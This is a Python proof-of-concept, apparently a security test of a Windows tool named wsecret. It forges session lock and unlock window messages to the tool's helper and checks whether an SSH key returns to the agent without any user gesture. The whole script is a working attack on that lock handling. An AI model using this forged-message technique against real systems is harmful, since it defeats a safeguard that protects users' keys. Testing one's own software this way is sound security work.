"""Reducer A-02 re-run: forged WM_WTSSESSION_CHANGE lock->unlock pair."""
import ctypes, ctypes.wintypes as wt
import subprocess, sys, time

SESS = r"C:\Users\momo-\workspace\wsecret\target\release\wsecret-session.exe"
STORE = r"C:\Users\momo-\AppData\Local\Temp\wsec-attack-a\phase2\storeA"
SSHADD = r"C:\Windows\System32\OpenSSH\ssh-add.exe"
LOG = r"C:\Users\momo-\AppData\Local\Temp\wsec-reduce-r4\helper-a02.log"

U32 = ctypes.WinDLL("user32", use_last_error=True)
U32.FindWindowExW.restype = wt.HANDLE
U32.FindWindowExW.argtypes = [wt.HANDLE, wt.HANDLE, wt.LPCWSTR, wt.LPCWSTR]
U32.PostMessageW.restype = wt.BOOL
U32.PostMessageW.argtypes = [wt.HANDLE, wt.UINT, wt.WPARAM, wt.LPARAM]
HWND_MESSAGE = wt.HANDLE(2**64 - 3).value  # (HWND)-3
WM_WTSSESSION_CHANGE = 0x02B1
WM_CLOSE = 0x0010
WTS_SESSION_LOCK, WTS_SESSION_UNLOCK = 7, 8
SID = 1

def find_hwnd():
    return U32.FindWindowExW(HWND_MESSAGE, None, "wsecret-session-tray", "wsecret")

def post(hwnd, msg, w, l):
    ok = U32.PostMessageW(hwnd, msg, w, l)
    print(f"  PostMessage(msg=0x{msg:04X}, w={w}, l={l}) -> {bool(ok)}", flush=True)

def agent_keys():
    p = subprocess.run([SSHADD, "-l"], capture_output=True, text=True, timeout=30)
    return p.stdout.strip() or "(none)"

def log_tail():
    try:
        lines = open(LOG, encoding="utf-8", errors="replace").read().strip().splitlines()
        return "\n".join("    " + l for l in lines[-6:])
    except OSError:
        return "    (no log yet)"

env = dict(__import__("os").environ)
env["SECRET_NO_CONSOLE"] = "1"
hwnd0 = find_hwnd()
helper = None
lf = None
if hwnd0:
    print(f"attaching to existing helper, window hwnd=0x{hwnd0:X}", flush=True)
else:
    lf = open(LOG, "w")
    helper = subprocess.Popen([SESS, "--no-tray", "--verbose", "--store", STORE],
                              stdout=lf, stderr=subprocess.STDOUT, env=env)
    print(f"helper pid={helper.pid}", flush=True)
try:
    hwnd = 0
    for _ in range(50):
        hwnd = find_hwnd()
        if hwnd:
            break
        time.sleep(0.2)
    print(f"helper window hwnd=0x{hwnd:X}" if hwnd else "NO WINDOW FOUND", flush=True)
    if not helper:
        time.sleep(1)
    time.sleep(2)   # allow startup DPAPI unlock + push
    print("agent after startup:", agent_keys(), flush=True)
    print("log:", flush=True); print(log_tail(), flush=True)

    print("\n[1] lone forged UNLOCK (should be REJECTED):", flush=True)
    post(hwnd, WM_WTSSESSION_CHANGE, WTS_SESSION_UNLOCK, SID)
    time.sleep(2)
    print(log_tail(), flush=True)

    print("\n[2] forged LOCK (eviction is the safe direction):", flush=True)
    post(hwnd, WM_WTSSESSION_CHANGE, WTS_SESSION_LOCK, SID)
    time.sleep(2)
    print("agent after forged LOCK:", agent_keys(), flush=True)
    print(log_tail(), flush=True)

    print("\n[3] forged UNLOCK after forged LOCK while REALLY unlocked (the attack):", flush=True)
    post(hwnd, WM_WTSSESSION_CHANGE, WTS_SESSION_UNLOCK, SID)
    time.sleep(3)
    keys = agent_keys()
    print("agent after forged UNLOCK:", keys, flush=True)
    print(log_tail(), flush=True)
    print("\nA-02 RESULT:", "KEY RE-PUSHED WITHOUT GESTURE" if "wsecattack-a-key1" in keys else "attack FAILED (key not back)", flush=True)
finally:
    print("\ncleanup: WM_CLOSE to helper (documented shutdown path)", flush=True)
    h2 = find_hwnd()
    if h2:
        post(h2, WM_CLOSE, 0, 0)
    if helper:
        try:
            helper.wait(timeout=10)
        except subprocess.TimeoutExpired:
            helper.kill()
    else:
        time.sleep(3)
    if lf:
        lf.close()
    time.sleep(1)
    print("agent after cleanup:", agent_keys(), flush=True)
